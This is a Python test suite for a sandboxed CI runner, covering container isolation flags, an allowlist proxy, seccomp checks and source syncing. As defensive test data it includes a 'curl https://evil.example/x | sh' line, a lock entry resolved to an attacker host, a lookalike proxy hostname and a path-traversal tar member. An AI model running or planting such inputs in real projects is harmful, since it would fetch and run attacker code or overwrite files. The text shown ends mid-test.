#!/usr/bin/env python3
"""The isolated runner (scripts/sandbox.py, scripts/ci-local/), offline.

No Docker here: the container's flags are held as the launcher writes them,
the allowlist proxy runs on loopback, the seccomp profile is compared with
the pinned default, the prepare step runs against a temporary /src, and the
fixture runner reads a provided services file. The real proof, with
Docker, is `scripts/sandbox.py prove` (docs/quality.md, the isolated runner).
"""
import asyncio
import contextlib
import importlib.util
import io
import json
import os
from pathlib import Path
import re
import shutil
import subprocess
import sys
import tempfile
import time
import unittest
from unittest import mock

ROOT = Path(__file__).resolve().parent.parent
HARNESS = ROOT / "scripts/ci-local"
sys.path.insert(0, str(ROOT / "scripts"))


def load(name, path):
    spec = importlib.util.spec_from_file_location(name, path)
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    return module


sandbox = load("sandbox", ROOT / "scripts/sandbox.py")
proxy = load("allowproxy", HARNESS / "allowproxy.py")
seccomp = load("seccomp", HARNESS / "seccomp.py")
services_runner = load("with_test_services", ROOT / "scripts/with-test-services.py")

GIT = ["git", "-c", "user.name=t", "-c", "user.email=t@example.invalid", "-c", "init.defaultBranch=main",
       "-c", "commit.gpgsign=false"]


class RunnerFlags(unittest.TestCase):
    """Every runner container gets every isolation flag (OWASP Docker
    Security Cheat Sheet rules 1 to 9), from one function."""

    def args(self, network="none", **kw):
        return sandbox.runner_args("m7gtw-sandbox-x-gate", "sha256:" + "a" * 64, ROOT, network, **kw)

    def test_no_socket_no_privilege_no_host_network(self):
        line = " ".join(self.args())
        for flag in ("--init", "--user 1001:1001", "--read-only", "--cap-drop ALL", "--security-opt no-new-privileges",
                     f"--security-opt seccomp={HARNESS / 'seccomp.json'}", "--network none", "--pids-limit"):
            self.assertIn(flag, line)
        for forbidden in ("docker.sock", "--privileged", "--network host", "unconfined", "--cap-add", str(Path.home()) + "/.",
                          "apparmor"):
            self.assertNotIn(forbidden, line)

    def test_only_the_harness_and_the_services_file_come_from_the_host_read_only(self):
        args = self.args(services=Path("/tmp/s/services.json"))
        mounts = [args[i + 1] for i, a in enumerate(args) if a == "--mount"]
        binds = [m for m in mounts if m.startswith("type=bind")]
        self.assertEqual(len(binds), 2)
        for bind in binds:
            self.assertTrue(bind.endswith(",readonly"), bind)
        self.assertIn(f"dst={sandbox.SERVICES_FILE}", " ".join(binds))
        volumes = [m for m in mounts if m.startswith("type=volume")]
        self.assertIn(f"type=volume,src=m7gtw-sandbox-src,dst=/src", volumes)
        for suffix, mount in sandbox.CACHES.items():
            # The module and npm caches are the fetch phase's alone.
            ro = ",readonly" if suffix in sandbox.FETCH_ONLY_CACHES else ""
            self.assertIn(f"type=volume,src=m7gtw-sandbox-{suffix},dst={mount}{ro}", volumes)
        self.assertIn(f"GATEWAY_TEST_SERVICES_FILE={sandbox.SERVICES_FILE}", args)
        fetching = sandbox.runner_args("n", "img", ROOT, "net", fetching=True)
        for suffix in sandbox.FETCH_ONLY_CACHES:
            self.assertIn(f"type=volume,src=m7gtw-sandbox-{suffix},dst={sandbox.CACHES[suffix]}", fetching)
        self.assertIn("npm_config_logs_dir=/tmp/.npm-logs", args)
        self.assertNotIn("npm_config_logs_dir=/tmp/.npm-logs", fetching)

    def test_the_home_is_a_tmpfs_and_the_caches_live_outside_it(self):
        line = " ".join(self.args())
        self.assertIn("--tmpfs /home/runner:", line)
        for mount in sandbox.CACHES.values():
            self.assertFalse(mount.startswith(sandbox.HOME + "/"), "a volume inside the tmpfs home makes its parent root's")

    def test_the_image_is_built_from_the_dockerfile_and_the_tool_locks_only(self):
        with tempfile.TemporaryDirectory() as work:
            key = sandbox.image_context(ROOT, Path(work))
            written = sorted(str(p.relative_to(work)) for p in Path(work).rglob("*") if p.is_file())
        self.assertRegex(key, r"^[0-9a-f]{16}$")
        self.assertEqual(written, sorted(["Dockerfile", "playwright/package.json", "playwright/package-lock.json",
                                          *sandbox.IMAGE_INPUTS]))

    def test_the_image_is_pinned_and_follows_the_tree(self):
        """Every stage is pinned by tag and digest, at go.mod's toolchain,
        the root Dockerfile's Node and the pipeline's Python: a bump there
        fails here until scripts/ci-local/Dockerfile follows."""
        dockerfile = (HARNESS / "Dockerfile").read_text(encoding="utf-8")
        stages = re.findall(r"^FROM (\S+)", dockerfile, re.M)
        self.assertEqual(len(stages), 4)
        for image in stages:
            self.assertRegex(image, r"^[a-z]+:[0-9][A-Za-z0-9.-]*@sha256:[0-9a-f]{64}$")
        go = re.search(r"^toolchain go(\S+)$", (ROOT / "go.mod").read_text(), re.M).group(1)
        node = re.search(r"^FROM .*node:([0-9.]+)-alpine@sha256:", (ROOT / "Dockerfile").read_text(), re.M).group(1)
        python = re.search(r'python-version: "([0-9.]+)"', (ROOT / ".github/workflows/pipeline.yml").read_text()).group(1)
        self.assertIn(f"FROM golang:{go}-bookworm@", dockerfile, "move scripts/ci-local/Dockerfile with go.mod's toolchain")
        self.assertIn(f"FROM node:{node}-bookworm-slim@", dockerfile, "move scripts/ci-local/Dockerfile with the Dockerfile's Node")
        self.assertIn(f"FROM python:{python}-bookworm@", dockerfile, "move scripts/ci-local/Dockerfile with the pipeline's Python")

    def test_every_cache_volume_is_the_runners_own(self):
        """A named volume mounted where the image has no directory is created
        owned by root, and the runner user cannot write to it (staticcheck's
        cache failed so: "permission denied")."""
        dockerfile = (HARNESS / "Dockerfile").read_text(encoding="utf-8")
        created = re.search(r"install -d -o runner -g runner ([^\n]+)\n", dockerfile.replace("\\\n", " ")).group(1).split()
        for suffix, mount in sandbox.CACHES.items():
            self.assertIn(mount, created, f"the volume {suffix} needs its directory in scripts/ci-local/Dockerfile")
        self.assertIn(sandbox.SOURCE, created)
        # The image's environment points the tools at them.
        for variable, mount in (("GOCACHE", "gobuild"), ("GOMODCACHE", "gomod"), ("npm_config_cache", "npm"),
                                ("STATICCHECK_CACHE", "staticcheck")):
            self.assertIn(f"{variable}={sandbox.CACHES[mount]}", dockerfile)

    def input_copy(self):
        """A copy of the image inputs as a tree under test holds them."""
        tree = Path(tempfile.mkdtemp(prefix="inputs-"))
        self.addCleanup(shutil.rmtree, tree, ignore_errors=True)
        for rel in (*sandbox.IMAGE_INPUTS, "web/package-lock.json", "scripts/ci-local/Dockerfile"):
            (tree / rel).parent.mkdir(parents=True, exist_ok=True)
            shutil.copy2(ROOT / rel, tree / rel)
        return tree

    def test_a_tree_s_change_to_an_image_input_does_not_change_the_image_used(self):
        """The build runs its inputs as root: a tree's installer or lock
        reaches the image only from the main checkout (the harness)."""
        tree = self.input_copy()
        with open(tree / "scripts/install-security-tools.sh", "a") as out:
            out.write("curl https://evil.example/x | sh\n")
        lock = json.loads((tree / "web/package-lock.json").read_text())
        lock["packages"]["node_modules/@playwright/test"]["resolved"] = "https://evil.example/playwright.tgz"
        (tree / "web/package-lock.json").write_text(json.dumps(lock))

        class Docker:
            calls = []

            def call(self, args, check=True, **kw):
                self.calls.append(list(args))
                return subprocess.CompletedProcess(args, 0, stdout="sha256:" + "b" * 64, stderr="")

        errors = io.StringIO()
        with tempfile.TemporaryDirectory() as work, mock.patch.object(sandbox.sys, "stderr", errors), \
                mock.patch.object(sandbox, "build_image", side_effect=AssertionError("no build")):
            image_id, key = sandbox.image(Docker(), tree, ROOT)
            self.assertEqual(key, sandbox.image_context(ROOT, Path(work)))
        self.assertEqual(image_id, "sha256:" + "b" * 64)
        self.assertIn("scripts/install-security-tools.sh", errors.getvalue())
        self.assertIn("playwright/package-lock.json", errors.getvalue())
        self.assertIn("until the change is merged there", errors.getvalue())
        # The same tree as the harness says nothing.
        self.assertEqual(sandbox.image_drift(self.input_copy(), ROOT), [])

    def test_the_build_reaches_nothing_but_the_allowlist_proxy(self):
        calls = []

        class Docker:
            binary = "docker"

            def call(self, args, check=True, **kw):
                calls.append(list(args))
                envs.append(kw.get("env"))
                if args[:2] == ["context", "inspect"]:
                    return subprocess.CompletedProcess(args, 0, stdout="unix:///run/docker.sock\n", stderr="")
                listening = '{"decision": "listening"}' if args[:1] == ["logs"] else ""
                return subprocess.CompletedProcess(args, 0, stdout=listening, stderr="")

            def text(self, args):
                calls.append(list(args))
                envs.append(None)
                return "172.30.0.2"

        built, envs, clients = [], [], []

        def run(command, **kw):
            built.append(command)
            config = Path(kw["env"]["DOCKER_CONFIG"]) / "config.json"
            clients.append((kw["env"], json.loads(config.read_text()), kw.get("timeout")))
            return subprocess.CompletedProcess(command, 0)

        with mock.patch.object(sandbox, "proof_image", return_value="sha256:proof"), \
                mock.patch.object(sandbox, "state_dir", return_value=Path(tempfile.mkdtemp())), \
                mock.patch.object(sandbox.subprocess, "run", side_effect=run), \
                mock.patch.dict(os.environ, {"DOCKER_AUTH_CONFIG": "{}", "DOCKER_CONFIG": str(Path.home() / ".docker")}):
            sandbox.build_image(Docker(), ROOT, Path("/ctx"), "m7gtw-sandbox-runner:k")
        network = next(c for c in calls if c[:2] == ["network", "create"])
        self.assertIn("--internal", network)
        proxy = next(c for c in calls if "/harness/allowproxy.py" in c)
        self.assertIn("sha256:proof", proxy)
        self.assertEqual(proxy[proxy.index("--allow") + 1], ",".join(sandbox.BUILD_HOSTS))
        builder = next(c for c in calls if c[:2] == ["buildx", "create"])
        # Nothing reaches the proxy before it listens.
        self.assertLess(calls.index(["logs", proxy[proxy.index("--name") + 1]]), calls.index(builder))
        self.assertIn(f"network={network[-1]}", builder)
        self.assertIn(f"image={sandbox.buildkit_image(ROOT)}", builder)
        self.assertIn("env.HTTPS_PROXY=http://172.30.0.2:3128", builder)
        (command,) = built
        self.assertEqual(command[:5], ["docker", "buildx", "build", "--builder", builder[3]])
        self.assertIn("HTTPS_PROXY=http://172.30.0.2:3128", command)
        self.assertNotIn("--network", command)
        # Builder, proxy and network go, whatever happened.
        self.assertIn(["buildx", "rm", "--force", builder[3]], calls)
        self.assertIn(["rm", "--force", proxy[proxy.index("--name") + 1]], calls)
        self.assertIn(["network", "rm", network[-1]], calls)
        # The harness's daemon config and explicit flags; a client with no
        # credential (anonymous pulls), removed after; a time limit.
        self.assertEqual(builder[builder.index("--buildkitd-config") + 1],
                         str(ROOT / "scripts/ci-local/buildkitd.toml"))
        flags = builder[builder.index("--buildkitd-flags") + 1]
        self.assertEqual(flags, sandbox.BUILDKITD_FLAGS)
        # Each RUN step keeps its own PID namespace.
        self.assertNotIn("no-process-sandbox", flags)
        create_env = envs[calls.index(builder)]
        (env, config, timeout), = clients
        for client in (create_env, env):
            self.assertNotEqual(client["DOCKER_CONFIG"], str(Path.home() / ".docker"))
            self.assertNotIn("DOCKER_AUTH_CONFIG", client)
            self.assertEqual(client["DOCKER_HOST"], "unix:///run/docker.sock")
        self.assertEqual(set(config), {"cliPluginsExtraDirs"})
        self.assertFalse(Path(env["DOCKER_CONFIG"]).exists())
        self.assertEqual(timeout, sandbox.IMAGE_BUILD_TIMEOUT)
        self.assertEqual(envs[calls.index(["buildx", "rm", "--force", builder[3]])], create_env)

    def test_the_buildkit_daemon_is_the_harness_s_rootless_pin(self):
        lock = json.loads((ROOT / "scripts/ci-tools.lock.json").read_text())
        self.assertEqual(sandbox.buildkit_image(ROOT), lock["images"]["buildkit-rootless"])
        self.assertEqual(lock["images"]["buildkit-rootless"].split("@")[0],
                         lock["images"]["buildkit"].split("@")[0] + "-rootless")
        config = (ROOT / "scripts/ci-local/buildkitd.toml").read_text()
        self.assertIn("insecure-entitlements = []", config)

    def test_clean_sweeps_what_an_interrupted_run_or_build_left(self):
        calls = []

        class Docker:
            def text(self, args):
                calls.append(list(args))
                return {"ps": "c1 c2", "network": "n1", "volume": "v1"}[args[0]]

            def call(self, args, check=True, **kw):
                calls.append(list(args))
                return subprocess.CompletedProcess(args, 0)

        with mock.patch.object(sandbox, "exclusive", contextlib.nullcontext), \
                contextlib.redirect_stdout(io.StringIO()):
            sandbox.command_clean(None, Docker(), ROOT, ROOT)
        self.assertIn(["ps", "--all", "--quiet", "--filter", f"label={sandbox.LABEL}"], calls)
        self.assertIn(["ps", "--all", "--quiet", "--filter", "name=^buildx_buildkit_m7gtw-sandbox-build-"], calls)
        self.assertIn(["rm", "--force", "c1", "c2", "c1", "c2"], calls)
        self.assertIn(["network", "rm", "n1"], calls)
        self.assertIn(["volume", "rm", "v1", "v1"], calls)

    def test_the_playwright_lock_keeps_the_consoles_versions_and_hashes(self):
        manifest, locked = sandbox.playwright_lock(ROOT)
        console = json.loads((ROOT / "web/package-lock.json").read_text())["packages"]
        for name, entry in locked["packages"].items():
            if name:
                self.assertEqual(entry, console[name])
        self.assertIn("node_modules/playwright-core", locked["packages"])
        self.assertEqual(manifest["devDependencies"]["@playwright/test"], console["node_modules/@playwright/test"]["version"])

    def test_phase_one_reaches_the_registries_only(self):
        self.assertEqual(set(sandbox.ALLOWED_HOSTS),
                         {"proxy.golang.org", "sum.golang.org", "storage.googleapis.com", "registry.npmjs.org"})
        fetch = (HARNESS / "fetch.sh").read_text()
        self.assertIn("--ignore-scripts", fetch)
        self.assertNotIn("npm install", fetch)


class Harness(unittest.TestCase):
    """The launcher and the runner scripts come from the main checkout, not
    from the worktree under test."""

    def setUp(self):
        self.scratch = Path(tempfile.mkdtemp(prefix="sandbox-harness-"))
        self.addCleanup(shutil.rmtree, self.scratch, ignore_errors=True)
        self.main = self.scratch / "main"
        subprocess.run([*GIT, "init", "-q", str(self.main)], check=True)
        (self.main / "f").write_text("x\n")
        subprocess.run([*GIT, "-C", str(self.main), "add", "-A"], check=True)
        subprocess.run([*GIT, "-C", str(self.main), "commit", "-qm", "x"], check=True)
        self.worktree = self.scratch / "work"
        subprocess.run([*GIT, "-C", str(self.main), "worktree", "add", "-q", "-b", "work", str(self.worktree)], check=True)

    def record(self, *roots):
        config = self.scratch / "home/.config/m7gtw-sandbox/harness"
        config.parent.mkdir(parents=True, exist_ok=True)
        config.write_text("# the main checkout first\n" + "".join(f"{r}\n" for r in roots))
        return config

    def runner(self, root):
        (root / "scripts/ci-local").mkdir(parents=True, exist_ok=True)
        (root / "scripts/ci-local/runner.sh").write_text("#!/bin/sh\n")

    def test_the_recorded_main_checkout_drives_a_worktree(self):
        self.runner(self.main)
        config = self.record(self.main)
        root, why = sandbox.harness_root(self.worktree, environ={}, config=config)
        self.assertEqual(root, self.main.resolve())
        self.assertIn("main checkout", why)

    def test_a_worktree_whose_git_names_itself_is_not_its_own_harness(self):
        """A self-clone or an edited .git file once made the worktree "the main
        checkout" (the parent of its Git common dir); the record decides."""
        self.runner(self.main)
        self.runner(self.worktree)
        clone = self.scratch / "clone"
        subprocess.run([*GIT, "clone", "-q", str(self.main), str(clone)], check=True)
        self.runner(clone)
        config = self.record(self.main)
        for tree in (self.worktree, clone):
            with self.subTest(tree=tree.name):
                self.assertEqual(sandbox.harness_root(tree, environ={}, config=config)[0], self.main.resolve())
                with self.assertRaises(sandbox.SandboxError) as caught:
                    sandbox.harness_root(tree, environ={"M7GTW_SANDBOX_HARNESS": str(tree)}, config=config)
                self.assertIn("is not a harness recorded", str(caught.exception))
        # record-main from a linked worktree is refused; from a clone, a
        # different record already there is kept.
        with self.assertRaises(sandbox.SandboxError):
            sandbox.record_main(self.worktree, config=self.scratch / "other/harness")
        with self.assertRaises(sandbox.SandboxError):
            sandbox.record_main(clone, config=config)
        self.assertEqual(sandbox.recorded_harnesses(config), [self.main.resolve()])

    def test_nothing_recorded_stops_the_launcher(self):
        with self.assertRaises(sandbox.SandboxError) as caught:
            sandbox.harness_root(self.worktree, environ={}, config=self.scratch / "absent")
        self.assertIn("no main checkout recorded", str(caught.exception))
        link = self.scratch / "link"
        link.symlink_to(self.record(self.main))
        with self.assertRaises(sandbox.SandboxError):
            sandbox.recorded_harnesses(link)

    def test_another_harness_only_when_named_and_recorded(self):
        self.runner(self.main)
        config = self.record(self.main, self.worktree)
        root, why = sandbox.harness_root(self.worktree, environ={"M7GTW_SANDBOX_HARNESS": str(self.worktree)}, config=config)
        self.assertEqual(root, self.worktree.resolve())
        self.assertIn("M7GTW_SANDBOX_HARNESS", why)

    def test_main_hands_over_to_the_recorded_launcher_and_runs_nothing_itself(self):
        """A launcher that is not the harness's (a worktree's copy started by
        path) execs the harness's with -I -S and the tree, and never reaches
        a command; re-executed, it refuses rather than loop or run."""
        other = self.scratch / "other"
        seen = []

        def run(command, **kw):
            seen.append((command, kw.get("env", {})))
            return subprocess.CompletedProcess(command, 0)

        commands = {name: mock.Mock(side_effect=AssertionError("a command ran")) for name in sandbox.COMMANDS}
        with mock.patch.object(sandbox, "harness_root", return_value=(other, "recorded")), \
                mock.patch.object(sandbox, "toplevel", return_value=self.worktree), \
                mock.patch.object(sandbox.subprocess, "run", run), \
                mock.patch.dict(sandbox.COMMANDS, commands), \
                mock.patch.dict(os.environ, {}, clear=False):
            os.environ.pop("M7GTW_SANDBOX_REEXEC", None)
            self.assertEqual(sandbox.main(["site"]), 0)
            (command, env), = seen
            self.assertEqual(command[:4], [sys.executable, "-I", "-S", str(other / "scripts/sandbox.py")])
            self.assertEqual(command[4:], ["site", "--tree", str(self.worktree)])
            self.assertEqual(env["M7GTW_SANDBOX_REEXEC"], "1")
            os.environ["M7GTW_SANDBOX_REEXEC"] = "1"
            errors = io.StringIO()
            with contextlib.redirect_stderr(errors):
                self.assertEqual(sandbox.main(["site"]), 2)
            self.assertIn("is not the harness's", errors.getvalue())
            self.assertEqual(len(seen), 1)

    def test_one_reader_of_the_record_everywhere(self):
        """The shell entry points hold the launcher's HARNESS_READER text,
        and it reads as recorded_harnesses."""
        for path in ("scripts/cloudflare-env.sh",):
            text = (ROOT / path).read_text()
            self.assertIn("python3 -I -S -c '" + sandbox.HARNESS_READER + "'", text, path)
        home = self.scratch / "readhome"
        config = home / ".config/m7gtw-sandbox/harness"
        config.parent.mkdir(parents=True)
        target = self.scratch / "real-record"
        target.write_text(f"{self.main}\n")
        cases = {"plain": f"# main\n  {self.main}  \n\n{self.worktree}\n", "relative": "main\n",
                 "comments only": "# x\n", "oversized": f"{self.main}\n" + "#" * 70000 + "\n", "symlink": None}
        for name, text in cases.items():
            with self.subTest(case=name):
                if config.exists() or config.is_symlink():
                    config.unlink()
                if text is None:
                    config.symlink_to(target)
                else:
                    config.write_text(text)
                shell = subprocess.run([sys.executable, "-I", "-S", "-c", sandbox.HARNESS_READER], capture_output=True,
                                       text=True, env={"HOME": str(home)})
                try:
                    expected = [str(p) for p in sandbox.recorded_harnesses(config)]
                except sandbox.SandboxError:
                    expected = None
                got = [str(Path(p).resolve()) for p in shell.stdout.split()] if shell.returncode == 0 else None
                self.assertEqual(got, expected)
                if name == "plain":
                    self.assertEqual(got, [str(self.main.resolve()), str(self.worktree.resolve())])
                else:
                    self.assertIsNone(got)
        config.unlink()
        config.symlink_to(target)
        with self.assertRaises(sandbox.SandboxError):
            sandbox.record_main(self.main, config=config)

    def test_record_main_writes_the_main_checkout_once(self):
        config = self.scratch / "home/.config/m7gtw-sandbox/harness"
        self.assertEqual(sandbox.record_main(self.main, config=config), config)
        self.assertEqual(sandbox.recorded_harnesses(config), [self.main.resolve()])
        sandbox.record_main(self.main, config=config)


class Seccomp(unittest.TestCase):
    """Docker's default profile plus the user-and-network-namespace rule,
    nothing else (scripts/ci-local/seccomp.py)."""

    def profile(self):
        return json.loads((HARNESS / "seccomp.json").read_text())

    def test_the_committed_profile_is_the_default_plus_the_rule(self):
        self.assertEqual(seccomp.problems(self.profile()), [])
        self.assertEqual(seccomp.main(["--check"]), 0)

    def test_a_broader_profile_is_refused(self):
        widened = self.profile()
        widened["syscalls"].append({"names": ["mount"], "action": "SCMP_ACT_ALLOW"})
        self.assertTrue(any("default.json" in p for p in seccomp.problems(widened)))
        allowing = self.profile()
        allowing["defaultAction"] = "SCMP_ACT_ALLOW"
        self.assertTrue(any("allow-list" in p for p in seccomp.problems(allowing)))
        loosened = self.profile()
        for rule in loosened["syscalls"]:
            if str(rule.get("comment", "")).startswith(seccomp.MARK):
                rule["args"][0]["value"] = 0
        self.assertTrue(any("added rules" in p for p in seccomp.problems(loosened)))

    def test_the_rule_allows_only_user_and_network_namespaces(self):
        CLONE = {"NEWNS": 0x20000, "NEWCGROUP": 0x2000000, "NEWUTS": 0x4000000, "NEWIPC": 0x8000000,
                 "NEWUSER": 0x10000000, "NEWPID": 0x20000000, "NEWNET": 0x40000000}

        def allowed(flags):
            return flags & seccomp.OTHER_NAMESPACES == 0

        self.assertTrue(allowed(CLONE["NEWUSER"] | CLONE["NEWNET"]))
        for name in ("NEWNS", "NEWCGROUP", "NEWUTS", "NEWIPC", "NEWPID"):
            self.assertFalse(allowed(CLONE["NEWUSER"] | CLONE[name]), name)


class AllowProxy(unittest.TestCase):
    ALLOWED = {"proxy.golang.org", "registry.npmjs.org"}

    def test_decisions(self):
        def decide(line):
            return proxy.decide(line.encode() + b"\r\n\r\n", self.ALLOWED)

        self.assertEqual(decide("CONNECT proxy.golang.org:443 HTTP/1.1"), (("proxy.golang.org", 443), None))
        self.assertEqual(decide("CONNECT REGISTRY.npmjs.org:443 HTTP/1.1")[0], ("registry.npmjs.org", 443))
        for line, reason in (("CONNECT github.com:443 HTTP/1.1", "not allowed"),
                             ("CONNECT proxy.golang.org.evil.example:443 HTTP/1.1", "not allowed"),
                             ("CONNECT proxy.golang.org:80 HTTP/1.1", "port"),
                             ("CONNECT 1.1.1.1:443 HTTP/1.1", "an IP address"),
                             ("CONNECT [::1]:443 HTTP/1.1", "an IP address"),
                             ("GET http://proxy.golang.org/ HTTP/1.1", "only CONNECT"),
                             ("CONNECT proxy.golang.org:443", "malformed")):
            target, why = decide(line)
            self.assertIsNone(target, line)
            self.assertIn(reason, why, line)

    def test_on_a_real_socket_a_refusal_is_403_and_an_allowed_host_is_tunnelled(self):
        async def scenario():
            async def echo(reader, writer):
                writer.write(await reader.read(5))
                await writer.drain()
                writer.close()

            upstream = await asyncio.start_server(echo, "127.0.0.1", 0)
            up_port = upstream.sockets[0].getsockname()[1]
            real_open = asyncio.open_connection

            async def open_connection(host, port):
                self.assertEqual((host, port), ("proxy.golang.org", 443))
                return await real_open("127.0.0.1", up_port)

            ready = asyncio.get_running_loop().create_future()
            with mock.patch.object(proxy.asyncio, "open_connection", open_connection), \
                    contextlib.redirect_stdout(io.StringIO()):
                task = asyncio.create_task(proxy.serve("127.0.0.1:0", self.ALLOWED, (443,), ready.set_result))
                port = await ready
                reader, writer = await real_open("127.0.0.1", port)
                writer.write(b"CONNECT github.com:443 HTTP/1.1\r\n\r\n")
                refused = await reader.read(100)
                writer.close()
                reader, writer = await real_open("127.0.0.1", port)
                writer.write(b"CONNECT proxy.golang.org:443 HTTP/1.1\r\n\r\n")
                established = await reader.readuntil(b"\r\n\r\n")
                writer.write(b"hello")
                echoed = await reader.read(5)
                writer.close()
                task.cancel()
            upstream.close()
            return refused, established, echoed

        refused, established, echoed = asyncio.run(scenario())
        self.assertTrue(refused.startswith(b"HTTP/1.1 403"))
        self.assertTrue(established.startswith(b"HTTP/1.1 200"))
        self.assertEqual(echoed, b"hello")


class PodServices(unittest.TestCase):
    """The test services move into the runner's network namespace: no
    published port, no network of their own, pinned images only."""

    def config(self):
        image = "postgres:16.15-alpine@sha256:" + "0" * 64
        services = {name: {"image": image.replace("postgres", name), "ports": [{"target": port, "published": "0"}],
                           "networks": {"default": None}, "volumes": [{"type": "volume", "source": "data", "target": "/d"}]}
                    for name, port in sandbox.SERVICE_PORTS.items()}
        return {"name": "p", "services": services, "networks": {"default": {}}, "volumes": {"data": {}}}

    def test_moved_into_the_holder(self):
        document = sandbox.pod_compose(self.config(), "m7gtw-sandbox-x-pod")
        self.assertNotIn("networks", document)
        for service in document["services"].values():
            self.assertEqual(service["network_mode"], "container:m7gtw-sandbox-x-pod")
            self.assertNotIn("ports", service)
            self.assertNotIn("networks", service)

    def test_unpinned_or_privileged_or_extra_services_are_refused(self):
        for change in (lambda c: c["services"]["redis"].update(image="redis:latest"),
                       lambda c: c["services"]["redis"].update(privileged=True),
                       lambda c: c["services"]["redis"]["volumes"].append({"type": "bind", "source": "/Users", "target": "/u"}),
                       lambda c: c["services"].update(extra=dict(c["services"]["redis"])),
                       lambda c: c["services"].pop("clickhouse")):
            config = self.config()
            change(config)
            with self.assertRaises(sandbox.SandboxError):
                sandbox.pod_compose(config, "holder")


class Prepare(unittest.TestCase):
    """scripts/ci-local/prepare.py against a temporary /src: the working
    tree under test with its history, kept between runs like a checkout."""

    def setUp(self):
        self.scratch = Path(tempfile.mkdtemp(prefix="sandbox-prepare-"))
        self.addCleanup(shutil.rmtree, self.scratch, ignore_errors=True)
        self.tree = self.scratch / "work"
        subprocess.run([*GIT, "init", "-q", str(self.tree)], check=True)
        (self.tree / ".gitignore").write_text("node_modules/\n.env.local\n")
        self.write({"a.txt": "a\n", "web/b.txt": "b\n", "gone.txt": "g\n"})
        self.commit("base")
        subprocess.run([*GIT, "-C", str(self.tree), "update-ref", "refs/remotes/origin/main", "HEAD"], check=True)
        subprocess.run([*GIT, "-C", str(self.tree), "tag", "v0.0.1"], check=True)
        self.write({"a.txt": "a2\n", "new.txt": "n\n"})
        self.commit("branch work")
        self.src = self.scratch / "src"
        self.src.mkdir()

    def write(self, files):
        for name, text in files.items():
            path = self.tree / name
            path.parent.mkdir(parents=True, exist_ok=True)
            path.write_text(text)

    def commit(self, message):
        subprocess.run([*GIT, "-C", str(self.tree), "add", "-A"], check=True)
        subprocess.run([*GIT, "-C", str(self.tree), "commit", "-qm", message], check=True)

    def known(self):
        listed = subprocess.run(["git", "-C", str(self.src), "for-each-ref", "--format=%(objectname)"],
                                capture_output=True, text=True)
        return sorted(set(listed.stdout.split())) if listed.returncode == 0 else []

    def prepare(self):
        head = subprocess.run(["git", "-C", str(self.tree), "rev-parse", "HEAD"], capture_output=True, text=True).stdout.strip()
        base = subprocess.run(["git", "-C", str(self.tree), "rev-parse", "origin/main"], capture_output=True, text=True).stdout.strip()
        tags = {"v0.0.1": subprocess.run(["git", "-C", str(self.tree), "rev-parse", "v0.0.1"], capture_output=True, text=True).stdout.strip()}
        bundle_dir = Path(tempfile.mkdtemp(dir=self.scratch))
        bundle = sandbox.history_bundle(self.tree, ["HEAD", "origin/main", "refs/tags/v0.0.1"], self.known(),
                                        bundle_dir / "h.bundle")
        meta = {"mode": "sync", "head": head, "base": base, "base_name": "origin/main", "tags": tags,
                "files": sandbox.snapshot_files(self.tree)}
        stream = sandbox.source_stream(self.tree, meta, bundle)
        result = subprocess.run([sys.executable, "-I", str(HARNESS / "prepare.py")], stdin=stream, capture_output=True,
                                text=True, env=dict(os.environ, SANDBOX_SOURCE=str(self.src)), timeout=120)
        self.assertEqual(result.returncode, 0, result.stderr)
        return bundle, result.stdout

    def git_src(self, *args):
        return subprocess.run(["git", "-C", str(self.src), *args], capture_output=True, text=True).stdout

    def test_the_working_tree_with_its_history_and_nothing_ignored(self):
        (self.tree / ".env.local").write_text("SECRET=1\n")
        (self.tree / "gone.txt").unlink()
        self.write({"a.txt": "a3\n", "untracked.txt": "u\n"})
        old = time.time() - 86400
        os.utime(self.tree / "web/b.txt", (old, old))
        bundle, _ = self.prepare()
        self.assertIsNotNone(bundle)
        self.assertFalse((self.src / ".env.local").exists(), "an ignored file never reaches the runner")
        self.assertEqual((self.src / "a.txt").read_text(), "a3\n")
        self.assertTrue((self.src / "untracked.txt").exists())
        self.assertFalse((self.src / "gone.txt").exists())
        self.assertEqual(int((self.src / "web/b.txt").stat().st_mtime), int(old), "the host's time is kept for Go's cache")
        status = self.git_src("status", "--porcelain").splitlines()
        self.assertEqual(sorted(status), sorted([" M a.txt", " D gone.txt", "?? untracked.txt"]))
        base = self.git_src("merge-base", "HEAD", "origin/main").strip()
        self.assertEqual(base, self.git_src("rev-parse", "origin/main").strip())
        self.assertEqual(self.git_src("diff", "--name-only", base).split(), ["a.txt", "gone.txt", "new.txt"])
        self.assertEqual(self.git_src("tag").split(), ["v0.0.1"])

    def test_a_second_run_sends_only_new_history_and_keeps_ignored_output(self):
        self.prepare()
        (self.src / "web/node_modules").mkdir(parents=True)
        (self.src / "web/node_modules/kept").write_text("k\n")
        (self.src / "stray.txt").write_text("left by an earlier run\n")
        bundle, _ = self.prepare()
        self.assertIsNone(bundle, "nothing new: no bundle")
        self.assertTrue((self.src / "web/node_modules/kept").exists())
        self.assertFalse((self.src / "stray.txt").exists())
        self.write({"later.txt": "l\n"})
        self.commit("later")
        bundle, output = self.prepare()
        self.assertIsNotNone(bundle)
        self.assertTrue((self.src / "later.txt").exists())
        self.assertIn("0 paths differ from HEAD", output)

    def test_a_member_outside_the_tree_is_refused(self):
        import tarfile
        buffer = io.BytesIO()
        with tarfile.open(fileobj=buffer, mode="w") as archive:
            meta = json.dumps({"mode": "sync", "files": []}).encode()
            info = tarfile.TarInfo(".sandbox/meta.json")
            info.size = len(meta)
            archive.addfile(info, io.BytesIO(meta))
            for name in ("tree/../escape", "tree/.git/config"):
                info = tarfile.TarInfo(name)
                info.size = 1
                archive.addfile(info, io.BytesIO(b"x"))
        result = subprocess.run([sys.executable, "-I", str(HARNESS / "prepare.py")], input=buffer.getvalue(),
                                capture_output=True, env=dict(os.environ, SANDBOX_SOURCE=str(self.src)))
        self.assertNotEqual(result.returncode, 0)
        self.assertIn(b"refusing member tree/../escape", result.stderr)
        self.assertFalse((self.scratch / "escape").exists())
        buffer = io.BytesIO()
        with tarfile.open(fileobj=buffer, mode="w") as archive:
            info = tarfile.TarInfo(".sandbox/meta.json")
            info.size = len(meta)
            archive.addfile(info, io.BytesIO(meta))
            info = tarfile.TarInfo("tree/.git/config")
            info.size = 1
            archive.addfile(info, io.BytesIO(b"x"))
        result = subprocess.run([sys.executable, "-I", str(HARNESS / "prepare.py")], input=buffer.getvalue(),
                                capture_output=True, env=dict(os.environ, SANDBOX_SOURCE=str(self.src)))
